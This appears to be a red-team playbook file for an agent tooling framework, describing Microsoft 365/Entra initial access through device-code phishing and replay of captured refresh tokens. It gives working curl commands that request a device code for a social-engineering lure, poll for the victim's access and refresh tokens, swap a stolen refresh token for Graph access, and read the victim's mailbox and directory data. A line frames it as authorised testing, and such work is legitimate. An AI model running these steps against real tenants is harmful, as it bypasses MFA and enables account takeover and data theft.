---
name: "O365 / Entra Credential & Token Harvest"
description: "Harvest and replay O365 / Entra ID access via the OAuth device-code flow and captured tokens (TokenTactics-style), skipping the password + MFA prompts."
roe_tier: operator-go
version: "1.0.0"
---

> Ported from Decepticon v2.2.2 (BitterSecurity, Apache-2.0) and modified for Oddjob. See LICENSE-THIRD-PARTY. Commands here are run by the operator from an authorised testing host: Ghosts run only their own task kinds. Record results in Oddjob (add_finding, add_logbook_entry). Stay inside scope and the rules of engagement.

# O365 / Entra Credential & Token Harvest

Two Microsoft-identity initial-access paths that avoid a fake password
page: the **device-code** flow and **token replay**. Both are favored
because the victim authenticates on the genuine Microsoft endpoint.

## Device-code flow

The attacker requests a device code; the victim is social-engineered
to enter it at the real `microsoft.com/devicelogin`. After they
complete sign-in (MFA included), the attacker polls and receives
access + refresh tokens.

```bash
TENANT=common
CLIENT=d3590ed6-52b3-4102-aeff-aad2292ab01c   # Office client id (example)
# 1. request a device code
curl -s https://login.microsoftonline.com/$TENANT/oauth2/v2.0/devicecode \
  -d "client_id=$CLIENT&scope=https://graph.microsoft.com/.default offline_access" | tee dc.json
# -> user_code + verification_uri go into the lure ("enter this code at ...")
# 2. poll for the token after the victim signs in
DC=$(jq -r .device_code dc.json)
curl -s https://login.microsoftonline.com/$TENANT/oauth2/v2.0/token \
  -d "grant_type=urn:ietf:params:oauth:grant-type:device_code&client_id=$CLIENT&device_code=$DC"
```

## Token replay (TokenTactics pattern)

A refresh token captured here (or via `evilginx2-proxy`) is exchanged
for access tokens against Graph, Outlook, SharePoint, Teams — each a
distinct resource scope — without re-auth.

```bash
RT=<captured-refresh-token>
curl -s https://login.microsoftonline.com/common/oauth2/v2.0/token \
  -d "grant_type=refresh_token&client_id=$CLIENT&refresh_token=$RT&scope=https://graph.microsoft.com/.default"
# use the returned access_token: Authorization: Bearer <token> against graph.microsoft.com
```

## Validate

A token is interesting; a Graph call returning the victim's mailbox /
directory data is the finding:
`curl -s -H "Authorization: Bearer $AT" https://graph.microsoft.com/v1.0/me`.

## Evidence

Tokens → `Credential` nodes (type `oauth-token`, with scope + expiry)
linked to the `User` node. Store ONLY under `evidence/phisher/` + the
knowledge graph.
